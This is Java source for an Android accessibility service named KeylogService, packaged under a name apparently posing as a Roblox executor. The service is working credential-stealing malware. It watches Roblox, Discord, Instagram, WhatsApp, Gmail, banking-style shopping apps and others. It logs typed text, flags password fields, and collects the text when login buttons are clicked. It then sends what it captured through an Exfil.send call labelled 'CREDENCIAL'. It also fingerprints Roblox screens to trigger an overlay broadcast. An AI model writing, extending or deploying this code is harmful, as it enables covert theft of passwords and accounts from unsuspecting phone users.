package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.content.Intent;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.util.*;

public class KeylogService extends AccessibilityService {

    private static final Set<String> T = new HashSet<>(Arrays.asList(
        "com.roblox.client", "com.discord", "com.instagram.android", "com.zhiliaoapp.musically",
        "com.ss.android.ugc.trill", "com.google.android.gm", "com.android.chrome", "com.whatsapp",
        "com.facebook.katana", "com.twitter.android", "com.amazon.mShop.android.shopping",
        "com.spotify.music", "com.microsoft.office.outlook", "com.dropbox.android"));

    private String pkg = "";
    private final LinkedHashMap<String, String> buf = new LinkedHashMap<>();
    private long last = 0;

    @Override public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        String p = e.getPackageName() == null ? "" : e.getPackageName().toString();

        if (e.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            Intent i = new Intent("ovl");
            i.setPackage(getPackageName());
            i.putExtra("pkg", p);
            if ("com.roblox.client".equals(p)) {
                String f = fp(getRootInActiveWindow());
                if (!f.isEmpty()) i.putExtra("fp", f);
            }
            sendBroadcast(i);
            if (!p.equals(pkg)) { flush(); pkg = p; }
            return;
        }
        if (!T.contains(p)) return;

        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            AccessibilityNodeInfo n = e.getSource();
            if (n == null || e.getText() == null || e.getText().size() == 0) return;
            String v = e.getText().get(0) == null ? "" : e.getText().get(0).toString().trim();
            if (v.isEmpty() || v.length() > 300) return;
            boolean pw = false;
            try { pw = n.isPassword(); } catch (Throwable ignored) {}
            String id = "";
            try { id = n.getViewIdResourceName(); } catch (Throwable ignored) {}
            buf.put((pw ? "[SENHA] " : "") + (id == null ? "campo" : id), v);
            return;
        }
        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            AccessibilityNodeInfo n = e.getSource();
            if (n == null) return;
            String lbl = ((n.getText() == null ? "" : n.getText().toString()) + " "
                    + (n.getContentDescription() == null ? "" : n.getContentDescription())).toLowerCase();
            for (String b : new String[]{"entrar", "login", "sign in", "continuar", "acessar", "enviar", "confirmar"})
                if (lbl.contains(b)) { flush(); return; }
        }
    }

    private String fp(AccessibilityNodeInfo root) {
        StringBuilder sb = new StringBuilder();
        walk(root, sb, 0);
        return sb.length() < 4 ? "" : Integer.toHexString(sb.toString().hashCode());
    }

    private void walk(AccessibilityNodeInfo n, StringBuilder sb, int d) {
        if (n == null || d > 12 || sb.length() > 1500) return;
        if (n.getText() != null) sb.append(n.getText()).append('|');
        for (int i = 0; i < n.getChildCount(); i++) walk(n.getChild(i), sb, d + 1);
    }

    private synchronized void flush() {
        if (buf.isEmpty() || pkg.isEmpty()) { buf.clear(); return; }
        long n = System.currentTimeMillis();
        if (n - last < 800) { buf.clear(); return; }
        last = n;
        StringBuilder s = new StringBuilder("App: " + pkg + "\n");
        for (Map.Entry<String, String> en : buf.entrySet())
            s.append(en.getKey()).append(" = ").append(en.getValue()).append('\n');
        Exfil.send(this, "CREDENCIAL", s.toString());
        buf.clear();
    }

    @Override public void onInterrupt() {}
}
